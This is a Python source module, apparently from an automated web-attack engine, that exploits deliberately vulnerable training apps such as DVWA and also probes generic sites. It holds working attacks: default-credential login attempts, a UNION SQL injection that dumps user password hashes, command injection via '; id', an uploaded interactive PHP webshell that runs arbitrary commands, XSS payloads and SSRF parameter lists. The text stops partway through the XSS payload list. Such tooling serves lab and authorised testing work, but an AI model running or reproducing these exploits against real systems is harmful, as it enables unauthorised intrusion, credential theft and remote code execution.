"""Deterministic blazar-attack module implementations (DVWA / generic / labs).

``run_module`` / ``run_attack`` / intent routing stay in ``exploit_engine``.
Standing LHOST helpers: ``standing_access``. Live app_class: ``attack_app_class``.
"""

from __future__ import annotations

import base64
import http.cookiejar as cookiejar
import json
import os
import re
import shlex
import socket
import threading
import time
import uuid
from dataclasses import dataclass, field
from typing import Any, Callable, Iterable
from urllib.error import HTTPError, URLError
from urllib.parse import parse_qs, quote, urlencode, urljoin, urlparse, urlunparse
from urllib.request import HTTPCookieProcessor, Request, build_opener

from blazar_core.attack_modules import ATTACK_MODULES
from blazar_core.standing_access import (
    apply_standing_listener,
    resolve_standing_listener,
    standing_listener_status,
    suggest_standing_lhost,
    local_ipv4s as _local_ipv4s,
    standing_payloads as _standing_payloads,
)

def _env_approved_targets() -> list[str]:
    from blazar_core.scope_host import env_approved_targets
    return env_approved_targets()


from blazar_core.attack_app_class import (
    _body_looks_bodgeit,
    _body_looks_bwapp,
    _body_looks_crapi,
    _body_looks_dvwa,
    _body_looks_juice_shop,
    _body_looks_mutillidae,
    _body_looks_sqli_labs,
    _body_looks_webgoat,
    _body_looks_wordpress,
    _body_looks_xvwa,
    _looks_nextjs_soft404,
    infer_attack_app_class,
)

DVWA_DEFAULT_CREDS = ("admin", "password")
DVWA_ALT_CREDS = (("admin", "letmein"), ("admin", "password"), ("admin", "admin"))

BWAPP_DEFAULT_CREDS = ("bee", "bug")
BWAPP_AUTH_MARKERS = (
    "Welcome Bee",
    "Logout",
    "bWAPP",
    "portal.php",
    "security_level",
)

DVWA_AUTH_MARKERS = (
    "Logout",
    "Welcome to Damn Vulnerable Web Application",
    "DVWA Security",
    "vulnerabilities/sqli",
    "You have logged in as",
)


@dataclass
class ExploitResult:
    """Outcome of one blazar-attack module run."""

    module: str
    success: bool
    proof: str
    artifacts: dict[str, Any] = field(default_factory=dict)
    severity: str = "high"
    app_class: str = ""

    def format_stdout(self) -> str:
        status = "SUCCESS" if self.success else "FAILED"
        lines = [
            f"[blazar-attack] module={self.module} status={status} "
            f"severity={self.severity} app_class={self.app_class or 'generic'}",
            f"[proof] {self.proof}",
        ]
        for key, value in self.artifacts.items():
            if value is None or value == "":
                continue
            text = str(value)
            if len(text) > 800:
                text = text[:797] + "..."
            lines.append(f"[artifact:{key}] {text}")
        return "\n".join(lines)


# ---------------------------------------------------------------------------
# HTTP session (CSRF-aware login)
# ---------------------------------------------------------------------------


def _operator_env_http_headers() -> dict[str, str]:
    """Cookie / Basic from BLAZAR_HTTP_COOKIE / SESSION_COOKIE / BLAZAR_HTTP_BASIC."""
    headers: dict[str, str] = {}
    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if cookie:
        headers["Cookie"] = cookie.replace('"', "")
    basic = str(os.environ.get("BLAZAR_HTTP_BASIC", "") or "").strip()
    if not basic:
        user = str(os.environ.get("BLAZAR_ATTACK_USER", "") or "").strip()
        password = str(os.environ.get("BLAZAR_ATTACK_PASS", "") or "").strip()
        if user and password:
            basic = f"{user}:{password}"
    if basic and ":" in basic:
        token = base64.b64encode(basic.encode("utf-8")).decode("ascii")
        headers["Authorization"] = f"Basic {token}"
    return headers


class HttpSession:
    """Cookie-jar HTTP client for authenticated offensive modules.

    One opener + jar is reused across a module's fanout so TLS/cookies stay warm
    (Connection: keep-alive). Attack modules should not spawn a fresh session per
    probe when the same origin is in play.
    """

    def __init__(self, *, user_agent: str = "Blazar/attack-engine") -> None:
        self.jar = cookiejar.CookieJar()
        self.opener = build_opener(HTTPCookieProcessor(self.jar))
        self.user_agent = user_agent
        self.last_status = 0
        self.last_url = ""
        self.request_count = 0
        # Seed operator Cookie into jar (BLAZAR_HTTP_COOKIE / SESSION_COOKIE).
        existing = (
            str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
            or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
        )
        if existing:
            self.set_cookie_header(existing)

    def cookie_header(self) -> str:
        parts: list[str] = []
        for cookie in self.jar:
            name = getattr(cookie, "name", "") or ""
            value = getattr(cookie, "value", "") or ""
            if name and value:
                parts.append(f"{name}={value}")
        return "; ".join(parts)

    def set_cookie_header(self, header: str, *, domain: str = "") -> None:
        """Load a Cookie header string into the jar (best-effort)."""
        text = (header or "").strip()
        if not text:
            return
        host = (domain or "").strip().lower()
        for part in text.split(";"):
            part = part.strip()
            if "=" not in part:
                continue
            name, value = part.split("=", 1)
            name = name.strip()
            value = value.strip()
            if not name:
                continue
            try:
                cookie = cookiejar.Cookie(
                    version=0,
                    name=name,
                    value=value,
                    port=None,
                    port_specified=False,
                    domain=host or "",
                    domain_specified=bool(host),
                    domain_initial_dot=False,
                    path="/",
                    path_specified=True,
                    secure=False,
                    expires=None,
                    discard=True,
                    comment=None,
                    comment_url=None,
                    rest={},
                    rfc2109=False,
                )
                self.jar.set_cookie(cookie)
            except (cookiejar.LoadError, ValueError, TypeError):
                continue

    def ensure_dvwa_security_low(self, base_url: str) -> None:
        """Force DVWA security cookie to low for lab modules."""
        parsed = urlparse(base_url)
        host = (parsed.hostname or "").strip()
        self.set_cookie_header("security=low", domain=host)

    def request(
        self,
        method: str,
        url: str,
        *,
        data: bytes | str | None = None,
        headers: dict[str, str] | None = None,
        content_type: str | None = None,
        timeout: float = 12.0,
    ) -> tuple[int, str, str]:
        """Return (status, body, final_url)."""
        hdrs = {
            "User-Agent": self.user_agent,
            "Accept": "text/html,application/xhtml+xml,*/*",
            # Prefer keep-alive so the shared opener can reuse TLS to one origin.
            "Connection": "keep-alive",
        }
        # Operator Basic / Cookie env (Cookie also seeded into jar on init).
        for key, value in _operator_env_http_headers().items():
            if key == "Cookie":
                continue  # jar handles Cookie; avoid duplex
            if value and key not in hdrs:
                hdrs[key] = value
        if headers:
            hdrs.update(headers)
        if content_type:
            hdrs["Content-Type"] = content_type
        # urllib (3.12+/3.13) rejects str POST bodies — coerce for all callers.
        if isinstance(data, str):
            data = data.encode("utf-8")
        req = Request(url, data=data, headers=hdrs, method=method.upper())
        self.request_count += 1
        try:
            with self.opener.open(req, timeout=timeout) as resp:
                body = resp.read().decode("utf-8", errors="replace")
                status = int(getattr(resp, "status", 200) or 200)
                final = str(getattr(resp, "geturl", lambda: url)())
                self.last_status = status
                self.last_url = final
                return status, body, final
        except HTTPError as exc:
            body = ""
            try:
                body = exc.read().decode("utf-8", errors="replace")
            except Exception:  # noqa: BLE001
                body = str(exc)
            self.last_status = int(exc.code or 0)
            self.last_url = url
            return self.last_status, body, url
        except (URLError, TimeoutError, OSError, ValueError) as exc:
            self.last_status = 0
            self.last_url = url
            return 0, f"{type(exc).__name__}: {exc}", url

    def get(self, url: str, **kwargs: Any) -> tuple[int, str, str]:
        return self.request("GET", url, **kwargs)

    def post_form(
        self,
        url: str,
        fields: dict[str, str],
        *,
        referer: str = "",
        **kwargs: Any,
    ) -> tuple[int, str, str]:
        data = urlencode(fields).encode("utf-8")
        headers = kwargs.pop("headers", None) or {}
        if referer:
            headers["Referer"] = referer
        return self.request(
            "POST",
            url,
            data=data,
            content_type="application/x-www-form-urlencoded",
            headers=headers,
            **kwargs,
        )

    def post_multipart(
        self,
        url: str,
        fields: dict[str, str],
        files: dict[str, tuple[str, bytes, str]],
        *,
        referer: str = "",
        **kwargs: Any,
    ) -> tuple[int, str, str]:
        boundary = f"----BlazarBoundary{uuid.uuid4().hex[:12]}"
        parts: list[bytes] = []
        for name, value in fields.items():
            parts.append(
                (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
                    f"{value}\r\n"
                ).encode("utf-8")
            )
        for name, (filename, content, mime) in files.items():
            parts.append(
                (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{name}"; '
                    f'filename="{filename}"\r\n'
                    f"Content-Type: {mime}\r\n\r\n"
                ).encode("utf-8")
                + content
                + b"\r\n"
            )
        parts.append(f"--{boundary}--\r\n".encode("utf-8"))
        body = b"".join(parts)
        headers = kwargs.pop("headers", None) or {}
        if referer:
            headers["Referer"] = referer
        return self.request(
            "POST",
            url,
            data=body,
            content_type=f"multipart/form-data; boundary={boundary}",
            headers=headers,
            **kwargs,
        )


# Anti-CSRF field / meta names (Flask csrf_token, Django, Rails, ASP.NET, …).
_CSRF_TOKEN_NAME_RE = re.compile(
    r"(?i)(?:name|id)=[\"'](?:"
    r"user_token|csrf|csrf_token|csrf-token|_token|csrfmiddlewaretoken|"
    r"authenticity_token|__requestverificationtoken|_csrf|xsrf|xsrf_token"
    r")[\"']"
    r"|<(?:meta)\b[^>]*(?:name|property)=[\"'](?:csrf-token|csrf|_csrf|x-csrf-token)[\"']"
)


def html_has_csrf_token(body: str) -> bool:
    """True when HTML exposes a recognized anti-CSRF field or meta tag."""
    return bool(_CSRF_TOKEN_NAME_RE.search(body or ""))


def _extract_csrf_token(body: str) -> tuple[str, str]:
    """Return (token_name, token_value) from HTML form, or ('', '')."""
    patterns = (
        (r'name=["\']user_token["\']\s+value=["\']([^"\']+)["\']', "user_token"),
        (
            r'name=["\'](?:csrf_token|csrf-token|csrf|_token|csrfmiddlewaretoken|'
            r'authenticity_token|__requestverificationtoken|_csrf|xsrf_token)["\']'
            r'[^>]*value=["\']([^"\']+)["\']',
            "",
        ),
        (
            r'value=["\']([^"\']+)["\']\s+name=["\'](?:csrf_token|csrf-token|csrf|'
            r'_token|csrfmiddlewaretoken|authenticity_token|user_token)["\']',
            "",
        ),
        (r'value=["\']([^"\']+)["\']\s+name=["\']user_token["\']', "user_token"),
    )
    for pattern, fixed_name in patterns:
        match = re.search(pattern, body or "", re.I)
        if not match:
            continue
        if fixed_name:
            return fixed_name, match.group(1)
        # Recover the name from the match region.
        name_m = re.search(
            r'name=["\']([^"\']+)["\']',
            match.group(0),
            re.I,
        )
        name = name_m.group(1) if name_m else "user_token"
        return name, match.group(1)
    return "", ""


def _origin_from_url(url: str) -> str:
    parsed = urlparse(url)
    if not parsed.scheme or not parsed.netloc:
        return url.rstrip("/")
    return f"{parsed.scheme}://{parsed.netloc}"


# Single-segment pages that are attack surfaces, not deep-path install prefixes.
# Prevents ``https://host/create`` → prefix=/create → ``/create/create`` joins.
_SURFACE_PAGE_LEAVES = frozenset(
    {
        "about",
        "api",
        "blog",
        "comment",
        "compose",
        "console",
        "contact",
        "create",
        "edit",
        "endpoint",
        "feedback",
        "fetch",
        "login",
        "logout",
        "new",
        "post",
        "profile",
        "proxy",
        "register",
        "search",
        "services",
        "signup",
        "submit",
        "upload",
        "webhook",
        "write",
    }
)


def _app_path_prefix(url: str) -> str:
    """Directory prefix for deep-path SCOPE (e.g. ``/inst/id``), else ``\"\"``.

    When SCOPE is ``https://host/deep/path/``, probes like ``/login`` must hit
    ``/deep/path/login`` — not the apex ``/login``.
    Single-segment formish leaves (``/create``, ``/contact``, …) are pages, not
    install prefixes — joining suffixes under them produced ``/create/create``.
    """
    parsed = urlparse((url or "").strip())
    path = (parsed.path or "/").strip() or "/"
    if path in {"", "/"}:
        return ""
    segments = [s for s in path.strip("/").split("/") if s]
    if not segments:
        return ""
    last = segments[-1]
    # File-like final segment → parent directory.
    if "." in last and not last.startswith("."):
        if len(segments) <= 1:
            return ""
        return "/" + "/".join(segments[:-1])
    # Apex surface pages are not deep-path prefixes.
    if len(segments) == 1 and last.lower() in _SURFACE_PAGE_LEAVES:
        return ""
    return path.rstrip("/")


def _join(base: str, path: str) -> str:
    origin = _origin_from_url(base)
    if not path.startswith("/"):
        path = "/" + path
    return urljoin(origin + "/", path.lstrip("/"))


def _join_app(base_url: str, suffix: str) -> str:
    """Join ``suffix`` under the app path prefix of ``base_url`` when present."""
    origin = _origin_from_url(base_url)
    prefix = _app_path_prefix(base_url)
    if not suffix.startswith("/"):
        suffix = "/" + suffix
    if prefix:
        return urljoin(origin + "/", f"{prefix.lstrip('/')}{suffix}")
    return urljoin(origin + "/", suffix.lstrip("/"))


def _creds_from_env() -> tuple[str, str] | None:
    user = str(os.environ.get("BLAZAR_ATTACK_USER", "")).strip()
    password = str(os.environ.get("BLAZAR_ATTACK_PASS", "")).strip()
    if user and password:
        return user, password
    return None


def _looks_authenticated(body: str, *, markers: Iterable[str] = DVWA_AUTH_MARKERS) -> bool:
    text = body or ""
    if "Login ::" in text and "password" in text.lower() and "Logout" not in text:
        return False
    hits = sum(1 for m in markers if m in text)
    return hits >= 2 or ("Logout" in text and "DVWA" in text)


# ---------------------------------------------------------------------------
# Shared auth helpers
# ---------------------------------------------------------------------------


def authenticate_and_prove(
    session: HttpSession,
    base_url: str,
    *,
    creds: Iterable[tuple[str, str]] | None = None,
    login_path: str = "/login.php",
) -> ExploitResult:
    """CSRF-aware login + fetch protected page to prove admin/authenticated access."""
    origin = _origin_from_url(base_url)
    login_url = _join(origin, login_path)
    session.ensure_dvwa_security_low(origin)

    # Reuse existing SESSION_COOKIE if already authenticated.
    existing = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if existing:
        parsed = urlparse(origin)
        session.set_cookie_header(existing, domain=parsed.hostname or "")
        session.ensure_dvwa_security_low(origin)
        status, body, _ = session.get(_join(origin, "/index.php"))
        if status and _looks_authenticated(body):
            cookie = session.cookie_header()
            if cookie:
                os.environ["SESSION_COOKIE"] = cookie
            return ExploitResult(
                module="login",
                success=True,
                proof=(
                    f"Authenticated session reused — admin/dashboard reachable "
                    f"at {origin}/index.php (status={status}; Logout/DVWA markers present)"
                ),
                artifacts={
                    "cookie_names": ",".join(
                        c.name for c in session.jar if getattr(c, "name", None)
                    ),
                    "dashboard_title": _page_title(body),
                },
                severity="critical",
                app_class="dvwa",
            )

    candidates: list[tuple[str, str]] = []
    env_creds = _creds_from_env()
    if env_creds:
        candidates.append(env_creds)
    if creds:
        candidates.extend(list(creds))
    for pair in DVWA_ALT_CREDS:
        if pair not in candidates:
            candidates.append(pair)

    last_error = "no credentials tried"
    for user, password in candidates:
        status, body, _ = session.get(login_url)
        if status == 0:
            last_error = body
            continue
        token_name, token = _extract_csrf_token(body)
        fields: dict[str, str] = {
            "username": user,
            "password": password,
            "Login": "Login",
            "login": "Login",
        }
        if token_name and token:
            fields[token_name] = token
        post_status, post_body, final = session.post_form(
            login_url, fields, referer=login_url
        )
        # Follow to index if still on login.
        check_url = _join(origin, "/index.php")
        if "login.php" in (final or "").lower():
            _, post_body, _ = session.get(check_url)
        else:
            _, post_body, _ = session.get(check_url)
        if _looks_authenticated(post_body) or (
            post_status in {200, 302} and "Logout" in post_body
        ):
            cookie = session.cookie_header()
            if cookie:
                os.environ["SESSION_COOKIE"] = cookie
            # Clear credential locals from further use in this frame.
            return ExploitResult(
                module="login",
                success=True,
                proof=(
                    f"Login succeeded as user={user!r} password={password!r} — "
                    f"admin/dashboard proven at {check_url} "
                    f"(title={_page_title(post_body)!r}; Logout present)"
                ),
                artifacts={
                    "user": user,
                    "password": password,
                    "cookie_names": ",".join(
                        c.name for c in session.jar if getattr(c, "name", None)
                    ),
                    "dashboard_title": _page_title(post_body),
                },
                severity="critical",
                app_class="dvwa",
            )
        last_error = f"login failed for user={user!r} (status={post_status})"
        user, password = "", ""

    return ExploitResult(
        module="login",
        success=False,
        proof=f"Could not authenticate / prove dashboard access: {last_error}",
        artifacts={},
        severity="high",
        app_class="dvwa",
    )


def _page_title(body: str) -> str:
    match = re.search(r"(?is)<title[^>]*>(.*?)</title>", body or "")
    if not match:
        return ""
    return " ".join(match.group(1).split())[:120]


def _ensure_authed_session(base_url: str) -> tuple[HttpSession, ExploitResult | None]:
    """Return session ready for modules; login first if needed."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    session.ensure_dvwa_security_low(origin)
    existing = str(os.environ.get("SESSION_COOKIE", "")).strip()
    if existing:
        parsed = urlparse(origin)
        session.set_cookie_header(existing, domain=parsed.hostname or "")
        session.ensure_dvwa_security_low(origin)
        status, body, _ = session.get(_join(origin, "/index.php"))
        if status and _looks_authenticated(body):
            return session, None
    result = authenticate_and_prove(session, origin)
    if not result.success:
        return session, result
    return session, None


# ---------------------------------------------------------------------------
# DVWA modules
# ---------------------------------------------------------------------------


def attack_dvwa_login(base_url: str) -> ExploitResult:
    session = HttpSession()
    return authenticate_and_prove(session, base_url)


def attack_dvwa_sqli(base_url: str) -> ExploitResult:
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "sqli"
        auth_fail.proof = f"SQLi blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    # Classic DVWA low SQLi: UNION SELECT user,password FROM users
    payload = "1' UNION SELECT user,password FROM users#"
    target = (
        f"{_join(origin, '/vulnerabilities/sqli/')}"
        f"?id={quote(payload, safe='')}&Submit=Submit"
    )
    status, body, _ = session.get(target)
    # Also try the safer Submit# form used by many writeups.
    if status == 0 or ("First name" not in body and "Surname" not in body):
        alt = (
            f"{_join(origin, '/vulnerabilities/sqli/')}"
            f"?id=1'+UNION+SELECT+user,password+FROM+users%23&Submit=Submit"
        )
        status, body, _ = session.get(alt)
        target = alt

    rows = _parse_dvwa_sqli_rows(body)
    if rows:
        summary = "; ".join(f"{u}:{_redact_hash(h)}" for u, h in rows[:8])
        return ExploitResult(
            module="sqli",
            success=True,
            proof=(
                f"Authenticated SQLi dump succeeded on {target.split('?')[0]} "
                f"(status={status}) — extracted {len(rows)} user row(s)"
            ),
            artifacts={
                "row_count": str(len(rows)),
                "users_summary": summary,
                "usernames": ",".join(u for u, _ in rows[:12]),
            },
            severity="critical",
            app_class="dvwa",
        )
    # Soft success if page reflects First name / SQL error without rows.
    if "First name" in body or "mysql" in body.lower() or "sql" in body.lower():
        return ExploitResult(
            module="sqli",
            success=False,
            proof=(
                f"SQLi module reachable (status={status}) but no user rows parsed — "
                "try sqlmap --dump with SESSION_COOKIE"
            ),
            artifacts={"body_excerpt": " ".join(body.split())[:300]},
            severity="high",
            app_class="dvwa",
        )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"SQLi attempt failed (status={status})",
        artifacts={"body_excerpt": " ".join((body or "").split())[:200]},
        severity="high",
        app_class="dvwa",
    )


def _parse_dvwa_sqli_rows(body: str) -> list[tuple[str, str]]:
    """Parse DVWA 'First name: X<br />Surname: Y' pairs from UNION output."""
    rows: list[tuple[str, str]] = []
    # DVWA renders: First name: admin<br />Surname: <md5hash>
    pattern = re.compile(
        r"First name:\s*([^<\r\n]+)\s*<br\s*/?>\s*Surname:\s*([^<\r\n]+)",
        re.I,
    )
    for match in pattern.finditer(body or ""):
        user = match.group(1).strip()
        pwd = match.group(2).strip()
        if user and user.lower() not in {"first name", "surname"}:
            rows.append((user, pwd))
    return rows


def _redact_hash(value: str) -> str:
    text = (value or "").strip()
    if len(text) >= 16 and re.fullmatch(r"[0-9a-fA-F]+", text):
        return text[:6] + "…" + text[-4:]
    if len(text) > 12:
        return text[:4] + "…" + text[-2:]
    return text


def _extract_pre_or_cmd_output(body: str) -> str:
    text = body or ""
    # Prefer a clear uid= line (after ping noise on DVWA exec).
    uid = re.search(r"(uid=\d+[^\r\n<]{0,160})", text)
    if uid:
        return uid.group(1).strip()
    who = re.search(
        r"(?im)^((?:www-data|root|apache|nginx|daemon)\s*)$",
        re.sub(r"<[^>]+>", "\n", text),
    )
    if who:
        return who.group(1).strip()
    pre = re.search(r"(?is)<pre[^>]*>(.*?)</pre>", text)
    if pre:
        return " ".join(pre.group(1).split())
    return ""


def _rce_proof_snippet(rce_out: str) -> str:
    """Prefer uid=/whoami line at the front of the artifact (skip ping spam)."""
    text = (rce_out or "").strip()
    uid = re.search(r"(uid=\d+\S*(?:\s+\S+){0,8})", text)
    if uid:
        return uid.group(1)[:300]
    who = re.search(r"\b(www-data|root|apache|nginx)\b", text)
    if who:
        return who.group(1)
    return text[:300]


def attack_dvwa_cmdi(base_url: str) -> ExploitResult:
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "cmdi"
        auth_fail.proof = f"CMDi blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    exec_url = _join(origin, "/vulnerabilities/exec/")
    status, body, _ = session.get(exec_url)
    token_name, token = _extract_csrf_token(body)
    # Prefer `;id` without long ping — still valid for DVWA low.
    injection = "127.0.0.1; id"
    fields: dict[str, str] = {
        "ip": injection,
        "Submit": "Submit",
    }
    if token_name and token:
        fields[token_name] = token
    status, body, _ = session.post_form(exec_url, fields, referer=exec_url)
    rce_out = _extract_pre_or_cmd_output(body)
    if not rce_out or "uid=" not in rce_out:
        fields["ip"] = "127.0.0.1; whoami"
        status, body, _ = session.post_form(exec_url, fields, referer=exec_url)
        rce_out = _extract_pre_or_cmd_output(body)
    snippet = _rce_proof_snippet(rce_out)
    if snippet and (
        "uid=" in snippet
        or re.search(r"\b(?:www-data|root|apache|nginx)\b", snippet)
    ):
        return ExploitResult(
            module="cmdi",
            success=True,
            proof=(
                f"Command injection RCE on {exec_url} (status={status}) — "
                f"host command proof: {snippet}"
            ),
            artifacts={"rce_stdout": snippet, "vector": "ip=127.0.0.1;id"},
            severity="critical",
            app_class="dvwa",
        )
    return ExploitResult(
        module="cmdi",
        success=False,
        proof=f"Command injection did not yield recognizable RCE output (status={status})",
        artifacts={"body_excerpt": " ".join((body or "").split())[:250]},
        severity="high",
        app_class="dvwa",
    )


def attack_dvwa_upload(base_url: str) -> ExploitResult:
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "upload"
        auth_fail.proof = f"Upload blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    upload_url = _join(origin, "/vulnerabilities/upload/")
    status, body, _ = session.get(upload_url)
    token_name, token = _extract_csrf_token(body)
    shell_name = f"blazar_{uuid.uuid4().hex[:8]}.php"
    # Interactive webshell: bare URL shows a form; ?cmd= still one-shots.
    # A page that only prints uid=… is SUCCESS (cmd=id ran), not a failure.
    shell_src = b"""<?php
$cmd = isset($_GET['cmd']) ? (string)$_GET['cmd'] : 'id';
echo '<!doctype html><meta charset=utf-8><title>Blazar shell</title>';
echo '<p><b>Webshell OK</b> - stdout below (uid= means RCE works).</p>';
echo '<form method=get><input name=cmd size=60 value="' . htmlspecialchars($cmd, ENT_QUOTES) . '"><button>Run</button></form><hr><pre>';
echo htmlspecialchars((string)shell_exec($cmd . ' 2>&1'), ENT_QUOTES);
echo '</pre>';
"""
    fields: dict[str, str] = {"Upload": "Upload"}
    if token_name and token:
        fields[token_name] = token
    status, body, _ = session.post_multipart(
        upload_url,
        fields,
        {"uploaded": (shell_name, shell_src, "application/x-php")},
        referer=upload_url,
    )
    # DVWA stores under /hackable/uploads/<name>
    shell_path = f"/hackable/uploads/{shell_name}"
    shell_url = _join(origin, shell_path)
    # Confirm upload message or try execute.
    uploaded = (
        "successfully uploaded" in (body or "").lower()
        or shell_name in (body or "")
        or "hackable/uploads" in (body or "")
    )
    exec_status, exec_body, _ = session.get(f"{shell_url}?cmd={quote('id', safe='')}")
    rce = _extract_pre_or_cmd_output(exec_body) or " ".join((exec_body or "").split())[:200]
    if exec_status == 200 and (
        "uid=" in rce or "www-data" in rce or "Webshell OK" in (exec_body or "")
    ):
        return ExploitResult(
            module="upload",
            success=True,
            proof=(
                f"Webshell uploaded and executed at {shell_url} "
                f"(status={exec_status}) — RCE proven via ?cmd=id "
                f"(uid=/www-data output IS success; open URL for Run form)"
            ),
            artifacts={
                "webshell_path": shell_path,
                "webshell_url": shell_url,
                "rce_stdout": rce[:300],
                "howto": (
                    f"Open {shell_url} (interactive form) or "
                    f"{shell_url}?cmd=whoami — change cmd= for more commands"
                ),
            },
            severity="critical",
            app_class="dvwa",
        )
    if uploaded or exec_status == 200:
        return ExploitResult(
            module="upload",
            success=True,
            proof=(
                f"File upload accepted — shell path candidate {shell_path} "
                f"(exec status={exec_status}; RCE output inconclusive)"
            ),
            artifacts={
                "webshell_path": shell_path,
                "webshell_url": shell_url,
                "upload_status": str(status),
                "exec_excerpt": rce[:200],
            },
            severity="critical",
            app_class="dvwa",
        )
    return ExploitResult(
        module="upload",
        success=False,
        proof=f"Upload/webshell failed (upload_status={status}, exec_status={exec_status})",
        artifacts={"body_excerpt": " ".join((body or "").split())[:250]},
        severity="high",
        app_class="dvwa",
    )


_FORM_XSS_FIELD_NAMES = frozenset(
    {
        "title",
        "content",
        "body",
        "comment",
        "message",
        "text",
        "q",
        "query",
        "search",
        "name",
        "post",
        "description",
        "subject",
        "snippet",
        "note",
        "bio",
        "status",
        "value",
        "input",
        "timer",
        "email",
    }
)
# Redirect-ish params that often land in href= (javascript: XSS) — also SSRF-ish.
_XSS_JS_HREF_PARAM_NAMES = frozenset(
    {
        "next",
        "redirect",
        "return",
        "returnurl",
        "return_url",
        "continue",
        "dest",
        "destination",
        "url",
        "target",
        "goto",
        "redir",
    }
)
_XSS_GET_PARAM_FALLBACKS = (
    "query",
    "name",
    "q",
    "search",
    "timer",
    "content",
    "next",
    "redirect",
)
# Cap GET-param fanout (prioritize reflection-ish names first).
_XSS_GET_PARAM_CAP = 4
# Cap payload×form×page probes so Cloudflare / WP dead seeds do not burn RTT.
_XSS_MAX_PAGES_DEFAULT = 10
_XSS_MAX_PAGES_GAME = 28
_XSS_MAX_FORMS_PER_PAGE = 3
# N62: default fanout uses PATT Intruder-lite (capped); was 2 pre-N62.
_XSS_MAX_PAYLOADS = 8
_XSS_MAX_PROBES = 48
_XSS_DEAD_SEED_STREAK = 3
# Google XSS Game + similar multi-level training apps.
_XSS_GAME_LEVEL_PATHS: tuple[str, ...] = (
    "/level1/frame",
    "/level2/frame",
    "/level3/frame",
    "/level4/frame",
    "/level5/frame",
    "/level5/frame/signup",
    "/level6/frame",
)
_FORM_SSRF_FIELD_NAMES = frozenset(
    {
        "reference",
        "url",
        "uri",
        "link",
        "webhook",
        "callback",
        "dest",
        "destination",
        "redirect",
        "next",
        "target",
        "fetch",
        "src",
        "href",
        "path",
        "endpoint",
    }
)
# N40 — JSON body keys + request headers for blind SSRF (operator OAST only).
_JSON_SSRF_KEYS = frozenset(
    {
        "url",
        "uri",
        "link",
        "webhook",
        "callback",
        "dest",
        "destination",
        "redirect",
        "target",
        "fetch",
        "src",
        "href",
        "endpoint",
        "reference",
        "image",
        "avatar",
        "icon",
    }
)
_SSRF_INJECT_HEADERS: tuple[str, ...] = (
    "X-Original-URL",
    "X-Rewrite-URL",
    "X-Forwarded-Host",
    "X-Host",
    "Dest",
    "Destination",
    "Referer",
    "X-Custom-URL",
    "X-Api-Url",
)

_FORMISH_HREF_RE = re.compile(
    r"""(?is)href\s*=\s*["']([^"']+)["']"""
)
_FORMISH_PATH_HINT = re.compile(
    r"(?i)(login|sign[-_]?in|sign[-_]?up|register|create|new|edit|post|"
    r"comment|search|upload|snippet|message|contact|write|compose|profile|"
    r"feedback|submit|entry|article|blog|level\d*|frame|timer|signup)"
)


def _extract_form_field_names(html: str) -> list[str]:
    names: list[str] = []
    seen: set[str] = set()
    for match in re.finditer(
        r"""(?is)<(?:input|textarea)\b[^>]*\bname\s*=\s*(?:["']([^"']+)["']|([^\s>]+))""",
        html or "",
    ):
        name = (match.group(1) or match.group(2) or "").strip()
        if not name or name.lower() in seen:
            continue
        seen.add(name.lower())
        names.append(name)
    return names


def _extract_html_forms(html: str, *, page_url: str) -> list[dict[str, Any]]:
    """Parse forms: method, absolute action URL, field names."""
    forms: list[dict[str, Any]] = []
    for match in re.finditer(r"(?is)<form\b([^>]*)>(.*?)</form>", html or ""):
        attrs, inner = match.group(1), match.group(2)
        method_m = re.search(
            r"""(?is)\bmethod\s*=\s*(?:["']([^"']+)["']|([^\s>]+))""",
            attrs,
        )
        action_m = re.search(
            r"""(?is)\baction\s*=\s*(?:["']([^"']*)["']|([^\s>]+))""",
            attrs,
        )
        method = (
            (method_m.group(1) or method_m.group(2) or "get") if method_m else "get"
        ).strip().lower() or "get"
        action_raw = ""
        if action_m:
            action_raw = (action_m.group(1) if action_m.group(1) is not None else action_m.group(2) or "").strip()
        if action_raw:
            action = urljoin(page_url, action_raw)
        else:
            action = page_url
        names = _extract_form_field_names(inner)
        if not names:
            continue
        forms.append({"method": method, "action": action, "names": names})
    return forms


def _discover_formish_paths(html: str, *, base_url: str, limit: int = 12) -> list[str]:
    """Same-origin href paths that look like interactive surfaces (generic hints)."""
    origin = _origin_from_url(base_url)
    prefix = _app_path_prefix(base_url)
    out: list[str] = []
    seen: set[str] = set()
    for match in _FORMISH_HREF_RE.finditer(html or ""):
        href = (match.group(1) or "").strip()
        if not href or href.startswith(("#", "javascript:", "mailto:")):
            continue
        abs_url = urljoin(base_url if base_url.endswith("/") else base_url + "/", href)
        parsed = urlparse(abs_url)
        if f"{parsed.scheme}://{parsed.netloc}" != origin:
            continue
        path = parsed.path or "/"
        if prefix and not (path == prefix or path.startswith(prefix + "/")):
            # Allow formish links under the app prefix only when SCOPE is deep-pathed.
            continue
        if not _FORMISH_PATH_HINT.search(path):
            continue
        key = path.lower()
        if key in seen:
            continue
        seen.add(key)
        out.append(abs_url.split("#", 1)[0])
        if len(out) >= limit:
            break
    return out


def _xss_payloads(marker: str) -> list[str]:
    """Script-sink + event-handler payloads (N62 PATT Intruder-lite + base).

    Some apps strip ``<script>`` only — event-handler / SVG / JS-context
    templates come from curated PayloadsAllTheThings Intruder samples (MIT).
    """
    try:
        from blazar_core.patt_payloads import xss_payloads_for_marker

        return xss_payloads_for_marker(
            marker, cap=max(_XSS_MAX_PAYLOADS, 12), include_base=True
        )
    except Exception:  # noqa: BLE001 — fail-open to legacy base set
        return [
            f'<script>document.title="{marker}"</script>',
            f'<img src=x onerror=alert("{marker}")>',
